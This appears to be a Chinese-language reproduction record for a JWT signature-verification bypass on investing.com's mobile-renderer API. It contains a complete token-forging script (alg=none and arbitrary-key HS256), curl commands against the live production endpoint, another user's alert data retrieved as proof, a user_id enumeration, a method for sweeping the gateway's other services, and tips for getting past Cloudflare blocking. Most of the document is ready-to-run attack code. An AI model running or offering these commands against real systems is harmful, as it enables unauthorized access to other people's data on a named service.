# investing.com endpoints mobile-renderer JWT 不验签 → 伪造 user_id 越权读个人提醒（复现记录）

## 0. 前置条件

- 目标：`https://endpoints.investing.com`（同网关另有 mobile-settings 等服务）
- 无需任何账号、Cookie、真实 Token；仅需 443 可达
- Cloudflare 前置，需带浏览器 UA；本机有全局代理/TUN 时 curl 加 `--noproxy '*'`（证书异常加 `-k`）
- 接口清单来自未授权 Swagger：`/swagger/swagger.json`

## 1. 基线：接口要求 JWT

```bash
curl -sk --noproxy '*' -i \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*' \
  'https://endpoints.investing.com/mobile-renderer/v1/personal-alerts?domain_id=1'
```

实测：

```
HTTP/1.1 401
{"code":401,"message":"JWT token expired, please refresh and retry"}
```

> 这条 401 文案是 mobile-renderer 自己的鉴权中间件，与 users 等服务的 `invalid auth data` 不同，可用于区分服务。

## 2. JWT 伪造脚本（alg=none / 任意密钥 HS256）

```python
#!/usr/bin/env python3
# forge.py <none|hs256> <user_id> [key]
import base64, hashlib, hmac, json, sys

def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

mode = sys.argv[1] if len(sys.argv) > 1 else 'none'
uid = int(sys.argv[2]) if len(sys.argv) > 2 else 10
key = sys.argv[3] if len(sys.argv) > 3 else 'secret'

header = {"alg": "none" if mode == 'none' else "HS256", "typ": "JWT"}
payload = {
    "user_id": uid,
    "udid": "probe-device-0001",
    "exp": 9999999999,
    "DeviceToken": "probe",
}

signing_input = b64u(json.dumps(header, separators=(',', ':')).encode()) + "." + \
                b64u(json.dumps(payload, separators=(',', ':')).encode())

if mode == 'none':
    token = signing_input + "."
else:
    sig = hmac.new(key.encode(), signing_input.encode(), hashlib.sha256).digest()
    token = signing_input + "." + b64u(sig)

print(token)
```

实测使用的 alg=none token（user_id=10）：

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxMCwidWRpZCI6InByb2JlLWRldmljZS0wMDAxIiwiZXhwIjo5OTk5OTk5OTk5LCJEZXZpY2VUb2tlbiI6InByb2JlIn0.
```

## 3. 越权读取任意用户的个人提醒

```bash
TOKEN=$(python forge.py none 10)
curl -sk --noproxy '*' -i \
  -H "Authorization: Bearer $TOKEN" \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*' \
  'https://endpoints.investing.com/mobile-renderer/v1/personal-alerts?domain_id=1'
```

实测（HTTP 200，1167 bytes）：

```json
{
  "price": [],
  "change_percent": [],
  "volume": [],
  "earnings": [],
  "economic_events": [
    {
      "id": "1239910",
      "user_id": 10,
      "economic_event_id": 235,
      "alert_frequency": "recurring",
      "pre_reminder": ["15m"],
      "is_active": true,
      "event": {
        "short_name": "Personal Spending",
        "long_name": "U.S. Personal Spending MoM"
      }
    }
  ],
  "authors": []
}
```

HS256 + 任意密钥同样通过（均 HTTP 200，1167 bytes）：

```bash
for k in "" secret changeme; do
  TOKEN=$(python forge.py hs256 10 "$k")
  echo -n "key=$k -> "
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
    -H "Authorization: Bearer $TOKEN" -H 'Accept: application/json' \
    'https://endpoints.investing.com/mobile-renderer/v1/personal-alerts?domain_id=1'
done
```

## 4. 数据随声明变化（IDOR 证明）

枚举 `user_id` 1..120：仅 `user_id=10` 返回非空 `economic_events`，其余为空数组。说明返回数据完全由未校验的 `user_id` 声明决定。

## 5. 负控：同网关其他服务验签正常

用同一个 alg=none token 打：

| 路径 | 结果 |
|---|---|
| `/users/v1/users?ids=1&domain_id=1` | 401 `{"message":"invalid auth data"}` |
| `/watchlist/v1/watchlist` | 401 `{"message":"invalid auth data"}` |
| `/notification-settings/v1/toggles` | 401 `{"message":"invalid auth data"}` |
| `/alerts/v1/personal-alerts/*` | 401 `{"message":"invalid auth data"}` |
| `/warren-conversation/api/v2/memory` | 401 `{"message":"invalid auth data"}` |

→ 缺陷是 mobile-renderer 服务**独立缺失验签**，不是网关全局。

## 6. 找同网关其他未验签服务

1. 从 `/swagger/swagger.json` 取全部微服务路径；
2. 用同一个伪造 token 横扫，按 401 文案分桶：
   - `invalid auth data` → 验签正常；
   - 服务自己的 401（如 `JWT token expired, please refresh and retry`）或直接 200 → 很可能只解析不验签；
3. 对可疑服务换 `user_id` 逐个验证 IDOR。
   （mobile-settings 与 mobile-renderer 即由此分别确认。）

## 7. 判据汇总

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 | 接口存在且要求凭据 |
| alg=none / 任意密钥 HS256 → 200 | 鉴权被绕过 |
| 换 user_id 返回对应数据 | 水平越权（IDOR）成立 |
| 同 token 打 users 等 → 401 invalid auth data | 缺陷仅限 mobile-renderer 服务 |

## 8. 影响边界

- 可读取任意注册用户的个人提醒配置（personal alerts）：提醒 id、关联经济事件 id/名称、`alert_frequency`、`pre_reminder`、`is_active`
- **不含**手机号 / 邮箱等 PII（users / email 微服务鉴权正常）

## 9. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 + Cloudflare 1020 | CF 规则拦截，换出口 IP / 加浏览器 UA |
| 401 `JWT token expired, please refresh and retry` | token 缺 `user_id`/`exp` 或 exp 已过期；伪造用 `exp=9999999999` |
| 401 `invalid auth data` | 打到了验签正常的微服务，换回 `/mobile-renderer/v1/*` |
| 404 或返回 HTML | 路径/Host 不对；用 `/swagger/swagger.json` 核对路径 |
| alg=none 也被拒 | 目标已修复为真验签 |